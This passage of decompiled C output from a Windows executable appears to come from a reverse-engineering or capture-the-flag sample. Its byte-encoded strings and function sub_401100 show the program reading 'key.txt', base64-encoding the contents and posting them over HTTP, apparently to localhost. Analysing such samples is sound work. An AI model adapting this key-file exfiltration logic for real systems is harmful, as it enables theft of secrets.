  87, 54, 52, 41, 32, 75, 69, 89, 0, 91, 33, 93, 32, 67, 111, 117, 108, 100, 32, 110, 111, 116, 32, 111, 112, 101, 110, 32, 105, 110, 116, 101, 
  114, 110, 101, 116, 32, 115, 101, 115, 115, 105, 111, 110, 46, 10, 0, 0, 0, 108, 111, 99, 97, 108, 104, 111, 115, 116, 0, 0, 0, 91, 33, 93, 
  32, 67, 111, 117, 108, 100, 32, 110, 111, 116, 32, 99, 111, 110, 110, 101, 99, 116, 32, 116, 111, 32, 115, 101, 114, 118, 101, 114, 58, 32, 
  37, 115, 10},
  {47, 0, 0, 0, 80, 79, 83, 84, 0, 0, 0, 0, 91, 33, 93, 32, 67, 111, 117, 108, 100, 32, 110, 111, 116, 32, 111, 112, 101, 110, 32, 105, 110, 
  116, 101, 114, 110, 101, 116, 32, 114, 101, 113, 117, 101, 115, 116, 46, 10, 0, 0, 0, 91, 33, 93, 32, 69, 114, 114, 111, 114, 32, 115, 101, 
  110, 100, 105, 110, 103, 32, 107, 101, 121, 32, 100, 97, 116, 97, 46, 10, 0, 0, 0, 0, 107, 101, 121, 46, 116, 120, 116, 0, 91, 33, 93, 32, 
  67, 111, 117, 108, 100, 32, 110, 111, 116, 32, 111, 112, 101, 110, 32, 107, 101, 121, 32, 102, 105, 108, 101, 58, 32, 37, 115, 10, 0, 0, 0, 
  0, 102, 108, 97, 114, 101, 98, 101, 97, 114, 115, 116, 97, 114, 101, 0, 0, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 
  111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 
  85, 86, 87, 88, 89, 90, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 43, 47, 0, 0, 0, 0, 0, 0, 0, 0, 72},
  {(void *)&dword_412000, "0*"},
  {3},
  {48, 42, 0, 0, 80, 87, 0, 0, 32, 121},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_401515},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_401642, (void *)sub_401656},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_402e8b},
  {254, 255, 255, 255},
  {(void *)sub_402e97},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_402fc5},
  {254, 255, 255, 255},
  {(void *)sub_402fd4},
  {254, 255, 255, 255, 0, 0, 0, 0, 196, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40334a},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 124, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_403633},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_404241},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4043d5},
  {0},
  {(void *)sub_40439f},
  {254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40450c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4049ef},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_404d97},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_404f12},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_405649, (void *)sub_40565c},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_405832, (void *)sub_405836},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4058c1},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 188, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_405b45},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 212, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40632f},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 204, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4063ff},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4064e7},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 200, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_407803},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 208, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4082d1},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40844b},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_4087e5},
  {0, 0, 0, 0, 254, 255, 255, 255, 0, 0, 0, 0, 216, 255, 255, 255, 0, 0, 0, 0, 254, 255, 255, 255},
  {(void *)sub_40c4a1, (void *)sub_40c4bd},
  {192, 18, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 252, 19, 1, 0, 0, 208, 0, 0, 188, 19, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 108, 20, 1, 0, 252, 208, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 212, 19, 1, 0, 226, 19, 1, 0, 238, 19, 1, 0, 160, 24, 1, 0, 144, 24, 1, 0, 120, 20, 
  1, 0, 138, 20, 1, 0, 158, 20, 1, 0, 186, 20, 1, 0, 198, 20, 1, 0, 214, 20, 1, 0, 230, 20, 1, 0, 254, 20, 1, 0, 22, 21, 1, 0, 38, 21, 1, 0, 
  54, 21, 1, 0, 76, 21, 1, 0, 90, 21, 1, 0, 112, 21, 1, 0, 130, 21, 1, 0, 152, 21, 1, 0, 174, 21, 1, 0, 192, 21, 1, 0, 208, 21, 1, 0, 222, 21, 
  1, 0, 246, 21, 1, 0, 8, 22, 1, 0, 30, 22, 1, 0, 42, 22, 1, 0, 64, 22, 1, 0, 90, 22, 1, 0, 112, 22, 1, 0, 138, 22, 1, 0, 164, 22, 1, 0, 190, 
  22, 1, 0, 218, 22, 1, 0, 248, 22, 1, 0, 32, 23, 1, 0, 40, 23, 1, 0, 60, 23, 1, 0, 80, 23, 1, 0, 92, 23, 1, 0, 106, 23, 1, 0, 120, 23, 1, 0, 
  130, 23, 1, 0, 150, 23, 1, 0, 162, 23, 1, 0, 180, 23, 1, 0, 190, 23, 1, 0, 202, 23, 1, 0, 214, 23, 1, 0, 226, 23, 1, 0, 244, 23, 1, 0, 10, 
  24, 1, 0, 30, 24, 1, 0, 46, 24, 1, 0, 64, 24, 1, 0, 78, 24, 1, 0, 96, 24, 1, 0, 116, 24, 1, 0, 128, 24, 1, 0, 176, 24, 1, 0, 0, 0, 0, 0, 70, 
  20, 1, 0, 50, 20, 1, 0, 30, 20, 1, 0, 10, 20, 1, 0, 86, 20, 1, 0, 0, 0, 0, 0, 136, 0, 67, 114, 101, 97, 116, 101, 70, 105, 108, 101, 65, 0, 
  192, 3, 82, 101, 97, 100, 70, 105, 108, 101, 0, 0, 82, 0, 67, 108, 111, 115, 101, 72, 97, 110, 100, 108, 101, 0, 75, 69, 82, 78, 69, 76, 51, 
  50, 46, 100, 108, 108, 0, 0, 113, 0, 73, 110, 116, 101, 114, 110, 101, 116, 67, 111, 110, 110, 101, 99, 116, 65, 0, 0, 87, 0, 72, 116, 116, 
  112, 79, 112, 101, 110, 82, 101, 113, 117, 101, 115, 116, 65, 0, 0, 91, 0, 72, 116, 116, 112, 83, 101, 110, 100, 82, 101, 113, 117, 101, 115, 
  116, 65, 0, 0, 151, 0, 73, 110, 116, 101, 114, 110, 101, 116, 79, 112, 101, 110, 65, 0, 107, 0, 73, 110, 116, 101, 114, 110, 101, 116, 67, 
  108, 111, 115, 101, 72, 97, 110, 100, 108, 101, 0, 87, 73, 78, 73, 78, 69, 84, 46, 100, 108, 108, 0, 134, 1, 71, 101, 116, 67, 111, 109, 109, 
  97, 110, 100, 76, 105, 110, 101, 65, 0, 0, 3, 73, 115, 68, 101, 98, 117, 103, 103, 101, 114, 80, 114, 101, 115, 101, 110, 116, 0, 4, 3, 73, 
  115, 80, 114, 111, 99, 101, 115, 115, 111, 114, 70, 101, 97, 116, 117, 114, 101, 80, 114, 101, 115, 101, 110, 116, 0, 203, 2, 72, 101, 97, 
  112, 65, 108, 108, 111, 99, 0, 234, 0, 69, 110, 99, 111, 100, 101, 80, 111, 105, 110, 116, 101, 114, 0, 202, 0, 68, 101, 99, 111, 100, 101, 
  80, 111, 105, 110, 116, 101, 114, 0, 238, 0, 69, 110, 116, 101, 114, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 
  0, 57, 3, 76, 101, 97, 118, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 0, 2, 2, 71, 101, 116, 76, 97, 115, 
  116, 69, 114, 114, 111, 114, 0, 0, 115, 4, 83, 101, 116, 76, 97, 115, 116, 69, 114, 114, 111, 114, 0, 0, 197, 1, 71, 101, 116, 67, 117, 114, 
  114, 101, 110, 116, 84, 104, 114, 101, 97, 100, 73, 100, 0, 0, 25, 1, 69, 120, 105, 116, 80, 114, 111, 99, 101, 115, 115, 0, 23, 2, 71, 101, 
  116, 77, 111, 100, 117, 108, 101, 72, 97, 110, 100, 108, 101, 69, 120, 87, 0, 0, 69, 2, 71, 101, 116, 80, 114, 111, 99, 65, 100, 100, 114, 
  101, 115, 115, 0, 0, 103, 3, 77, 117, 108, 116, 105, 66, 121, 116, 101, 84, 111, 87, 105, 100, 101, 67, 104, 97, 114, 0, 17, 5, 87, 105, 100, 
  101, 67, 104, 97, 114, 84, 111, 77, 117, 108, 116, 105, 66, 121, 116, 101, 0, 74, 2, 71, 101, 116, 80, 114, 111, 99, 101, 115, 115, 72, 101, 
  97, 112, 0, 0, 100, 2, 71, 101, 116, 83, 116, 100, 72, 97, 110, 100, 108, 101, 0, 0, 243, 1, 71, 101, 116, 70, 105, 108, 101, 84, 121, 112, 
  101, 0, 209, 0, 68, 101, 108, 101, 116, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 99, 2, 71, 101, 116, 
  83, 116, 97, 114, 116, 117, 112, 73, 110, 102, 111, 87, 0, 19, 2, 71, 101, 116, 77, 111, 100, 117, 108, 101, 70, 105, 108, 101, 78, 97, 109, 
  101, 65, 0, 0, 37, 5, 87, 114, 105, 116, 101, 70, 105, 108, 101, 0, 20, 2, 71, 101, 116, 77, 111, 100, 117, 108, 101, 70, 105, 108, 101, 78, 
  97, 109, 101, 87, 0, 0, 167, 3, 81, 117, 101, 114, 121, 80, 101, 114, 102, 111, 114, 109, 97, 110, 99, 101, 67, 111, 117, 110, 116, 101, 114, 
  0, 193, 1, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 80, 114, 111, 99, 101, 115, 115, 73, 100, 0, 121, 2, 71, 101, 116, 83, 121, 115, 
  116, 101, 109, 84, 105, 109, 101, 65, 115, 70, 105, 108, 101, 84, 105, 109, 101, 0, 218, 1, 71, 101, 116, 69, 110, 118, 105, 114, 111, 110, 
  109, 101, 110, 116, 83, 116, 114, 105, 110, 103, 115, 87, 0, 0, 97, 1, 70, 114, 101, 101, 69, 110, 118, 105, 114, 111, 110, 109, 101, 110, 
  116, 83, 116, 114, 105, 110, 103, 115, 87, 0, 211, 4, 85, 110, 104, 97, 110, 100, 108, 101, 100, 69, 120, 99, 101, 112, 116, 105, 111, 110, 
  70, 105, 108, 116, 101, 114, 0, 0, 165, 4, 83, 101, 116, 85, 110, 104, 97, 110, 100, 108, 101, 100, 69, 120, 99, 101, 112, 116, 105, 111, 
  110, 70, 105, 108, 116, 101, 114, 0, 227, 2, 73, 110, 105, 116, 105, 97, 108, 105, 122, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 
  99, 116, 105, 111, 110, 65, 110, 100, 83, 112, 105, 110, 67, 111, 117, 110, 116, 0, 178, 4, 83, 108, 101, 101, 112, 0, 192, 1, 71, 101, 116, 
  67, 117, 114, 114, 101, 110, 116, 80, 114, 111, 99, 101, 115, 115, 0, 192, 4, 84, 101, 114, 109, 105, 110, 97, 116, 101, 80, 114, 111, 99, 
  101, 115, 115, 0, 0, 197, 4, 84, 108, 115, 65, 108, 108, 111, 99, 0, 0, 199, 4, 84, 108, 115, 71, 101, 116, 86, 97, 108, 117, 101, 0, 200, 4, 
  84, 108, 115, 83, 101, 116, 86, 97, 108, 117, 101, 0, 198, 4, 84, 108, 115, 70, 114, 101, 101, 0, 24, 2, 71, 101, 116, 77, 111, 100, 117, 
  108, 101, 72, 97, 110, 100, 108, 101, 87, 0, 0, 207, 2, 72, 101, 97, 112, 70, 114, 101, 101, 0, 0, 10, 3, 73, 115, 86, 97, 108, 105, 100, 67, 
  111, 100, 101, 80, 97, 103, 101, 0, 104, 1, 71, 101, 116, 65, 67, 80, 0, 0, 55, 2, 71, 101, 116, 79, 69, 77, 67, 80, 0, 0, 114, 1, 71, 101, 
  116, 67, 80, 73, 110, 102, 111, 0, 24, 4, 82, 116, 108, 85, 110, 119, 105, 110, 100, 0, 62, 3, 76, 111, 97, 100, 76, 105, 98, 114, 97, 114, 
  121, 69, 120, 87, 0, 0, 138, 3, 79, 117, 116, 112, 117, 116, 68, 101, 98, 117, 103, 83, 116, 114, 105, 110, 103, 87, 0, 0, 87, 1, 70, 108, 
  117, 115, 104, 70, 105, 108, 101, 66, 117, 102, 102, 101, 114, 115, 0, 0, 154, 1, 71, 101, 116, 67, 111, 110, 115, 111, 108, 101, 67, 80, 0, 
  0, 172, 1, 71, 101, 116, 67, 111, 110, 115, 111, 108, 101, 77, 111, 100, 101, 0, 0, 210, 2, 72, 101, 97, 112, 82, 101, 65, 108, 108, 111, 99, 
  0, 105, 2, 71, 101, 116, 83, 116, 114, 105, 110, 103, 84, 121, 112, 101, 87, 0, 0, 103, 4, 83, 101, 116, 70, 105, 108, 101, 80, 111, 105, 
  110, 116, 101, 114, 69, 120, 0, 0, 212, 2, 72, 101, 97, 112, 83, 105, 122, 101, 0, 0, 45, 3, 76, 67, 77, 97, 112, 83, 116, 114, 105, 110, 
  103, 87, 0, 0, 135, 4, 83, 101, 116, 83, 116, 100, 72, 97, 110, 100, 108, 101, 0, 0, 36, 5, 87, 114, 105, 116, 101, 67, 111, 110, 115, 111, 
  108, 101, 87, 0, 143, 0, 67, 114, 101, 97, 116, 101, 70, 105, 108, 101, 87},
};
int dword_412000 = -1153374642;
int dword_412004 = 0x44bf19b1;
struct data_412008 data_412008 = {
  {1, 22, 2, 2, 3, 2, 4, 24, 5, 13, 6, 9, 7, 12, 8, 12, 9, 12, 10, 7, 11, 8, 12, 22, 13, 22, 15, 2, 16, 13, 17, 18, 18, 2, 33, 13, 53, 2, 65, 
  13, 67, 2, 80, 17, 82, 13, 83, 13, 87, 22, 89, 11, 108, 13, 109, 32, 112, 28, 114, 9, 6, 22, 128, 10, 129, 10, 130, 9, 131, 22, 132, 13, 145, 
  41, 158, 13, 161, 2, 164, 11, 167, 13, 183, 17, 206, 2, 215, 11, 1816},
  {12},
};
__declspec(align(16)) struct data_412170 data_412170 = {
  {12},
  {8},
  {(void *)&byte_413f40},
  {0},
  {(void *)&byte_413f40},
  {1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 2},
  {"(null)", (void *)&byte_40d168},
  -1,
  {0},
  {255, 255, 255, 255, 128, 10},
  -1,
  {0},
  {0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 
  16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32},
  {0},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 
  115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 
  86, 87, 88, 89, 90},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 16, 16, 
  16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 32, 32, 32, 
  32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 102, 103, 104, 
  105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 69, 70, 71, 72, 
  73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90},
  {1, 2, 4, 8},
  (int)(void *)&byte_412778,
  {164, 3, 0, 0, 96, 130, 121, 130, 33, 0, 0, 0, 0, 0, 0, 0, 166, 223, 0, 0, 0, 0, 0, 0, 161, 165, 0, 0, 0, 0, 0, 0, 129, 159, 224, 252, 0, 0, 
  0, 0, 64, 126, 128, 252, 0, 0, 0, 0, 168, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 254, 0, 0, 0, 0, 0, 0, 181, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 65, 254, 0, 0, 0, 0, 0, 0, 182, 3, 0, 0, 207, 162, 228, 162, 26, 0, 229, 162, 232, 162, 
  91, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 126, 161, 254, 0, 0, 0, 0, 81, 5, 0, 0, 81, 218, 94, 
  218, 32, 0, 95, 218, 106, 218, 50, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 211, 216, 222, 224, 249, 0, 0, 49, 126, 129, 254, 
  0, 0, 0, 0, 1},
  {0},
  {67},
  {"Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sunday", "Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday", "Jan", "Feb", 
  "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec", "January", "February", "March", "April", "May", "June", "July", 
  "August", "September", "October", "November", "December", "AM", "PM", "MM/dd/yy", "dddd, MMMM dd, yyyy", "HH:mm:ss"},
  {1},
  {(void *)&byte_40e1b0, (void *)&byte_40e1b8, (void *)&byte_40e1c0, (void *)&byte_40e1c8, (void *)&byte_40e1d0, (void *)&byte_40e1d8, 
  (void *)&byte_40e1e0, (void *)&byte_40e1e8, (void *)&byte_40e1f8, (void *)&byte_40e208, (void *)&byte_40e218, (void *)&byte_40e22c, 
  (void *)&byte_40e240, (void *)&byte_40e250, (void *)&byte_40e264, (void *)&byte_40e26c, (void *)&byte_40e274, (void *)&byte_40e27c, 
  (void *)&byte_40e284, (void *)&byte_40e28c, (void *)&byte_40e294, (void *)&byte_40e29c, (void *)&byte_40e2a4, (void *)&byte_40e2ac, 
  (void *)&byte_40e2b4, (void *)&byte_40e2bc, (void *)&byte_40e2c4, (void *)&byte_40e2d4, (void *)&byte_40e2e8, (void *)&byte_40e2f4, 
  (void *)&byte_40e284, (void *)&byte_40e300, (void *)&byte_40e30c, (void *)&byte_40e318, (void *)&byte_40e328, (void *)&byte_40e33c, 
  (void *)&byte_40e34c, (void *)&byte_40e360, (void *)&byte_40e374, (void *)&byte_40e37c, (void *)&byte_40e384, (void *)&byte_40e398, 
  (void *)&byte_40e3c0, (void *)&byte_40e3d4},
  (int)(void *)&byte_412c00,
  {1},
  {(void *)&byte_412a94},
  {0},
  {(void *)&byte_412a94},
  {0},
  {(void *)&byte_412a94},
  {0},
  {(void *)&byte_412a94},
  {0},
  {(void *)&byte_412a94},
  {0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 1},
  {(void *)&dword_412d00},
  {0},
  {(void *)&byte_40e560, (char *)&byte_40e764 + 644, (char *)&byte_40e764 + 1028, (void *)&off_412a98},
  {0},
  -2,
  {(int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, 
  (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef, (int)(void *)sub_4078ef},
  {0},
  1,
  {0},
  {(void *)&dword_412d00},
  {46},
  (int)(void *)&byte_412cfc,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  (int)(void *)&byte_413e4c,
  {127, 127, 127, 127, 127, 127, 127, 127},
  (int)(void *)&byte_412d50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  (int)(void *)&byte_413e50,
  {46},
  {(void *)&byte_40e560, (void *)&byte_40e762},
  {0, 0, 0, 0, 32, 5, 147, 25},
  0,
  0,
  0,
  {2},
  {(void *)&byte_40e764},
  {0},
  -2,
};
int dword_4130c8 = 1;
int dword_4130e0;
int dword_4130e4;
int dword_4130f0;
int dword_4130f4;
int dword_4130fc;
int dword_413100;
int dword_413104;
int dword_413140;
int dword_4131dc;
int dword_4131e0;
int dword_4131e4;
int dword_4131e8;
int dword_4131ec;
int dword_4131f0;
int dword_4131f4;
int dword_4131f8;
int dword_413200;
int dword_413204;
int dword_41340c;
int dword_413410;
int dword_413414;
int dword_413418[2];
int dword_413424;
int dword_413428;
int dword_413430;
int dword_413438;
int dword_413454;
struct data_413458 data_413458;
int dword_413e44;
int dword_413e48;
struct data_413e4c data_413e4c;
__declspec(align(16)) struct data_413f40 data_413f40;
#pragma pack(pop)


int __cdecl sub_401100(void)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int v6;
  unsigned int v7;
  int v8;
  int var_8000C;
  _BYTE var_80008 [524288];

  var_8000C = 0;
  v1 = CreateFileA("key.txt",-0x80000000, 0, 0, 3, 128, 0);
  if (v1 != -1) {
    // never ran
    ReadFile(v1, var_80008, 524288,&var_8000C, 0);
    CloseHandle(v1);
    v2 = (unsigned int)var_8000C;
    if (v2 == 0) {
      return 1;
    }
    sub_401250(var_80008, v2);
    if (v2 % 3 == 0) {
      v3 = 0;
    }
    else {
      v3 = v2 / 3 * 3 - v2 + 3;
    }
    v4 = (v3 + v2) / 3 << 2;
    v5 = sub_401427(1, v4 + 1);
    v6 = sub_4012a0(var_80008, v2, v5, v4);
    if (v6 == 0) {
      return 0;
    }
    for (v7 = 0; v7 < v4; v7 += 4) {
      v8 = sub_401000(v7 + v5);
      if (v8 == 0) {
        return 0;
      }
    }
    return 1;
  }
  sub_40147c("[!] Could not open key file: %s\n");
  return 0;
}


int __cdecl sub_401240(void)
{

  sub_401100();
  return 0;
}


void __cdecl sub_401418(void)
{
  int in_RCX;
  int v1;
  int v2;
  int v3;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_fffffcd8;
  int unaff_RBP;
  int in_stack_0;

  if (in_RCX == dword_412000) {
    return;
  }
  v1 = IsProcessorFeaturePresent(23);
  if (v1 != 0) {
    // never ran
    __fastfail(2);
  }
  dword_4131f0 = v1;
  dword_4131ec = v2;
  dword_4131e8 = v3;
  dword_4131e4 = unaff_RBX;
  dword_4131e0 = unaff_RSI;
  dword_4131dc = unaff_RDI;
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_pushfd();
  !asm_pushfd();
  dword_413200 = in_stack_fffffcd8;
  dword_4131f4 = unaff_RBP;
  dword_4131f8 = in_stack_0;
  dword_413204 = 0 + 4;
  dword_413140 = 65537;
  dword_4130fc = in_stack_0;
  dword_4130f0 = -0x3ffffbf7;
  dword_4130f4 = 1;
  dword_413100 = 1;
  dword_413104 = 2;
  sub_4016b0(&off_40d158);
  return;
}


int __cdecl sub_40147c(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  // right only while nothing it calls raises an exception: what it does then is not written
